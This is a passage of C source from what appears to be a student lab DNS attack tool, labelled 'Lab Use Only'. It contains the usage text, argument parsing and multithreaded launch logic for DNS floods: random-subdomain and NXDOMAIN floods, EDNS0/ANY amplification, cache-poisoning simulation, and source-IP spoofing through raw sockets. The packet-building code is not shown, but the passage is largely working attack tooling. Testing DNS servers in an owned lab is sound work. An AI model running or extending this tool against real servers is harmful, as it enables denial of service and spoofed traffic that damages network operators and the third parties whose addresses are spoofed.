    printf(C_RED   "  ║  " C_DIM   "  Wordlist: n0kovo_subdomains_huge  " C_RED "|" C_YELLOW "  Lab Use Only  " C_RED "     ║\n" C_RESET);
    printf(C_RED   "  ╚══════════════════════════════════════════════════════════════╝\n" C_RESET);
    printf("\n");
    fflush(stdout);
}

void print_usage(char *progname) {
    print_banner();
    printf("\nUsage: %s <dns_server> <target_domain> [options]\n\n", progname);
    printf("Required:\n");
    printf("  dns_server        IP of DNS server (e.g., 192.168.18.143)\n");
    printf("  target_domain     Domain to target (e.g., lab.local)\n\n");
    printf("Attack Options:\n");
    printf("  -t N              Number of threads (1-%d, default: 4)\n", MAX_THREADS);
    printf("  -d N              Duration in seconds (default: 60)\n");
    printf("  -r N              Queries per second total (default: 1000)\n");
    printf("  -p N              DNS server port (default: 53; Technitium Docker = 5353)\n");
    printf("  -w PATH           Subdomain wordlist (default: %s)\n", DEFAULT_WORDLIST ? DEFAULT_WORDLIST : "none");
    printf("  -W PATH           NXDOMAIN wordlist  (default: %s)\n", DEFAULT_NXDOMAIN_WORDLIST ? DEFAULT_NXDOMAIN_WORDLIST : "none");
    printf("  -B PATH           IP blacklist for SPOOFED source IPs (needs root)\n");
    printf("    --ip-blacklist  Alias for -B. Each packet gets a random src IP from this list.\n");
    printf("  --type TYPE       Query type (A, NS, MX, TXT, ANY, etc)\n");
    printf("  --random-subdomains   Wordlist subdomain flood (requires -w wordlist)\n");
    printf("  --random-types        Randomize query types\n");
    printf("  --amplification       DNS amplification (EDNS0 + ANY)\n");
    printf("  --cache-poison        Cache poisoning simulation\n");
    printf("  --random-ports        New socket per packet (true port randomization)\n");
    printf("  --nxdomain-flood      NXDOMAIN flood (requires -W wordlist)\n");
    printf("  --edns0-buffer        Large EDNS0 buffer (4096)\n");
    printf("  --all-attacks         Enable everything\n\n");
    printf("NOTE: Wordlists are REQUIRED. The tool will exit if they cannot be loaded.\n\n");
    printf("Example:\n");
    printf("  %s 192.168.18.143 lab.local -t 8 -r 5000 --random-subdomains --random-ports\n", progname);
    printf("  %s 192.168.18.143 lab.local --all-attacks -t 16 -r 20000 -d 120\n", progname);
    printf("  sudo %s 192.168.18.143 lab.local -t 8 -r 5000 \\\n", progname);
    printf("       --random-subdomains -w wordlists/subdomains.txt \\\n");
    printf("       -B wordlists/ip-blacklist/merged-list.txt\n\n");
}

int main(int argc, char **argv) {
    attack_config_t config = {
        .thread_count        = 4,
        .duration            = 60,
        .qps                 = 1000,
        .random_subdomains   = 0,
        .random_types        = 0,
        .dns_amplification   = 0,
        .cache_poisoning     = 0,
        .random_source_ports = 0,
        .slow_loris          = 0,
        .dnssec_dos          = 0,
        .nxdomain_flood      = 0,
        .edns0_buffer        = 0,
        .query_type          = 0,
        .port                = 53,
    };
    /* wordlist defaults are NULL — paths stay zero-initialized */

    signal(SIGINT, sigint_handler);
    srand(time(NULL) ^ getpid());

    if (argc < 3) { print_usage(argv[0]); return 1; }

    strncpy(config.dns_server,    argv[1], sizeof(config.dns_server) - 1);
    strncpy(config.target_domain, argv[2], sizeof(config.target_domain) - 1);

    for (int i = 3; i < argc; i++) {
        if      (strcmp(argv[i], "-t") == 0 && i+1 < argc) {
            config.thread_count = atoi(argv[++i]);
            if (config.thread_count > MAX_THREADS) config.thread_count = MAX_THREADS;
            if (config.thread_count < 1)           config.thread_count = 1;
        }
        else if (strcmp(argv[i], "-d") == 0 && i+1 < argc) config.duration   = atoi(argv[++i]);
        else if (strcmp(argv[i], "-r") == 0 && i+1 < argc) config.qps        = atoi(argv[++i]);
        else if (strcmp(argv[i], "-p") == 0 && i+1 < argc) config.port       = atoi(argv[++i]);
        else if (strcmp(argv[i], "-w") == 0 && i+1 < argc)
            strncpy(config.wordlist_path, argv[++i], sizeof(config.wordlist_path) - 1);
        else if (strcmp(argv[i], "-W") == 0 && i+1 < argc)
            strncpy(config.nxdomain_wordlist_path, argv[++i], sizeof(config.nxdomain_wordlist_path) - 1);
        else if ((strcmp(argv[i], "-B") == 0 || strcmp(argv[i], "--ip-blacklist") == 0) && i+1 < argc) {
            strncpy(config.ip_blacklist_path, argv[++i], sizeof(config.ip_blacklist_path) - 1);
            config.spoof_source_ip = 1;
        }
        else if (strcmp(argv[i], "--type")              == 0 && i+1 < argc)
            config.query_type = get_type_from_string(argv[++i]);
        else if (strcmp(argv[i], "--random-subdomains") == 0) config.random_subdomains   = 1;
        else if (strcmp(argv[i], "--random-types")      == 0) config.random_types        = 1;
        else if (strcmp(argv[i], "--amplification")     == 0) config.dns_amplification   = 1;
        else if (strcmp(argv[i], "--cache-poison")      == 0) config.cache_poisoning     = 1;
        else if (strcmp(argv[i], "--random-ports")      == 0) config.random_source_ports = 1;
        else if (strcmp(argv[i], "--nxdomain-flood")    == 0) config.nxdomain_flood      = 1;
        else if (strcmp(argv[i], "--edns0-buffer")      == 0) config.edns0_buffer        = 1;
        else if (strcmp(argv[i], "--all-attacks")       == 0) {
            config.random_subdomains = config.random_types = config.dns_amplification =
            config.cache_poisoning   = config.random_source_ports = config.nxdomain_flood =
            config.edns0_buffer      = 1;
        }
    }

    /* ── Load wordlists — MANDATORY, exits on failure ── */
    if (config.random_subdomains) {
        printf(C_CYAN "[*] Loading subdomain wordlist...\n" C_RESET);
        loading_bar("  subdomains", 40, 18000);
        load_wordlist(config.wordlist_path);   /* exits on failure */
    }

    if (config.nxdomain_flood) {
        printf(C_CYAN "[*] Loading NXDOMAIN wordlist...\n" C_RESET);
        loading_bar("  nxdomain  ", 40, 18000);
        load_nxdomain_wordlist(config.nxdomain_wordlist_path);   /* exits on failure */
    }

    if (config.spoof_source_ip) {
        printf(C_CYAN "[*] Loading IP blacklist for source-IP spoofing...\n" C_RESET);
        loading_bar("  ip-list   ", 40, 18000);
        load_ip_blacklist(config.ip_blacklist_path);   /* exits on failure */
        printf(C_YELLOW "[!] Raw sockets active — requires root / CAP_NET_RAW.\n" C_RESET);
        printf(C_YELLOW "[!] SIMULATION ONLY — your capstone lab must own every target.\n" C_RESET);
    }

    print_banner();
    printf(C_WHITE "  Target " C_RED "►" C_RESET " " C_YELLOW C_BOLD "%s" C_RESET
           C_DIM "  (" C_RESET C_CYAN "%s" C_RESET C_DIM ")\n" C_RESET,
           config.target_domain, config.dns_server);
    printf(C_DIM   "  ────────────────────────────────────────────────────\n" C_RESET);

    char rate_str[32];
    if (config.qps == 0) snprintf(rate_str, sizeof(rate_str), "UNLIMITED");
    else                 snprintf(rate_str, sizeof(rate_str), "%d qps", config.qps);

    printf(C_CYAN  "  Threads   " C_RESET C_WHITE C_BOLD "%-4d" C_RESET
           C_DIM " · " C_RESET
           C_CYAN  "Duration  " C_RESET C_WHITE C_BOLD "%ds" C_RESET
           C_DIM " · " C_RESET
           C_CYAN  "Rate  " C_RESET C_WHITE C_BOLD "%s\n" C_RESET,
           config.thread_count, config.duration, rate_str);

    printf(C_DIM "  ────────────────────────────────────────────────────\n" C_RESET);
    printf("  %s %-24s  %s %-20s\n",
           config.random_subdomains  ? C_GREEN "▶" C_RESET : C_DIM "·" C_RESET, "random-subdomains",
           config.nxdomain_flood     ? C_GREEN "▶" C_RESET : C_DIM "·" C_RESET, "nxdomain-flood");
    printf("  %s %-24s  %s %-20s\n",
           config.random_types       ? C_GREEN "▶" C_RESET : C_DIM "·" C_RESET, "random-types",
           config.dns_amplification  ? C_GREEN "▶" C_RESET : C_DIM "·" C_RESET, "amplification");
    printf("  %s %-24s  %s %-20s\n",
           config.cache_poisoning    ? C_GREEN "▶" C_RESET : C_DIM "·" C_RESET, "cache-poison",
           config.random_source_ports? C_GREEN "▶" C_RESET : C_DIM "·" C_RESET, "random-ports");
    printf("  %s %-24s  %s %-20s\n",
           config.edns0_buffer       ? C_GREEN "▶" C_RESET : C_DIM "·" C_RESET, "edns0-buffer (4096)",
           config.spoof_source_ip    ? C_GREEN "▶" C_RESET : C_DIM "·" C_RESET, "ip-blacklist spoof");
    if (config.spoof_source_ip) {
        printf(C_DIM "  src-IP pool " C_RESET C_WHITE C_BOLD "%zu" C_RESET
               C_DIM " blacklisted addrs loaded\n" C_RESET, ip_count);
    }
    printf(C_DIM "  ────────────────────────────────────────────────────\n\n" C_RESET);
    fflush(stdout);

    animated_countdown(3);

    stats.start_time      = time(NULL);
    stats.last_stats_time = stats.start_time;

    pthread_t threads[MAX_THREADS];
    pthread_t stats_tid;

    for (int i = 0; i < config.thread_count; i++) {
        if (pthread_create(&threads[i], NULL, attack_thread, &config) != 0) {
            perror("pthread_create");
            config.thread_count = i;
            break;
        }
    }
    pthread_create(&stats_tid, NULL, stats_thread, NULL);

    int elapsed = 0;
    while (running && elapsed < config.duration) { sleep(1); elapsed++; }
    running = 0;

    printf("\n\n[+] Waiting for threads to finish...\n");
    for (int i = 0; i < config.thread_count; i++) pthread_join(threads[i], NULL);
    pthread_join(stats_tid, NULL);

    printf(CUR_SHOW);
    printf("\n");
    printf(C_RED    "  ╔════════════════════════════════════════════╗\n" C_RESET);
    printf(C_RED    "  ║  " C_WHITE C_BOLD "       ATTACK COMPLETE              " C_RED "  ║\n" C_RESET);
    printf(C_RED    "  ╚════════════════════════════════════════════╝\n\n" C_RESET);
    printf(C_CYAN   "  Total packets   " C_RESET C_WHITE C_BOLD "%lu\n"    C_RESET, stats.packets_sent);
    printf(C_CYAN   "  Duration        " C_RESET C_WHITE C_BOLD "%ld s\n"  C_RESET, time(NULL) - stats.start_time);
    printf(C_CYAN   "  Avg rate        " C_RESET C_WHITE C_BOLD "%.1f qps\n" C_RESET,
           stats.packets_sent / (double)(time(NULL) - stats.start_time));
    printf(C_CYAN   "  Wordlist used   " C_RESET C_WHITE C_BOLD "%zu / %zu\n" C_RESET,
           wl_cursor < wl_count ? wl_cursor : wl_count, wl_count);
    printf(C_GREEN  "  Responses       " C_RESET C_WHITE C_BOLD "%lu\n"    C_RESET, stats.successful_responses);
    printf(C_RED    "  Errors          " C_RESET C_WHITE C_BOLD "%lu\n\n"  C_RESET, stats.socket_errors);

    printf(C_DIM "  Query type distribution:\n" C_RESET);
    int shown = 0;
    for (int i = 0; i < 65536 && shown < 10; i++) {
        if (!stats.queries_by_type[i]) continue;
        const char *tn = "UNKNOWN";
        switch(i) {
            case TYPE_A:    tn = "A";     break;
            case TYPE_NS:   tn = "NS";    break;
            case TYPE_MX:   tn = "MX";    break;
            case TYPE_TXT:  tn = "TXT";   break;
            case TYPE_RP:   tn = "RP";    break;
            case TYPE_SOA:  tn = "SOA";   break;
            case TYPE_AAAA: tn = "AAAA";  break;
            case TYPE_DNAME:tn = "DNAME"; break;
            case TYPE_ANY:  tn = "ANY";   break;
            case TYPE_ANAME:tn = "ANAME"; break;
            case TYPE_CNAME:tn = "CNAME"; break;
            case TYPE_PTR:  tn = "PTR";   break;
        }
        printf(C_DIM "  ├─ " C_RESET C_CYAN "%-6s" C_RESET C_DIM " (%3d)" C_RESET
               ": " C_WHITE C_BOLD "%lu" C_RESET " queries\n",
               tn, i, stats.queries_by_type[i]);
        shown++;
    }

    /* Free wordlist memory */
    if (wl_words) {
        for (size_t i = 0; i < wl_count; i++) free(wl_words[i]);
        free(wl_words);
    }
    if (nx_words) {
        for (size_t i = 0; i < nx_count; i++) free(nx_words[i]);
        free(nx_words);
    }
    if (ip_list) {
        free(ip_list);
        ip_list = NULL;
    }

    printf("\n" C_GREEN C_BOLD "  [✓] Done. Check DNS server logs for anomalies.\n" C_RESET);
    return 0;
}
